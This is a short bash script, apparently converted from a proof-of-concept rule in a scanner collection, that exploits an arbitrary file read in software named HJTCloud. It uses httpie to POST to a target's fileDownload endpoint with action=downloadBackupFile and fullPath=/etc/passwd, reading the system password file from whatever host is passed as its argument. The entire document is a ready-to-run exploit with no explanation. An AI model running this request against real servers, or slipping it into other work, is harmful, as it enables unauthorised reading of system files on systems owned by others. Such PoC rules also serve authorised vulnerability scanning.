#!/bin/bash
# Converted from pocs\hjtcloud-arbitrary-fileread.yml


echo "Using ./bin/httpie.exe to run rule linux0..."
./bin/httpie.exe POST "$1/fileDownload?action=downloadBackupFile" "fullPath=/etc/passwd"
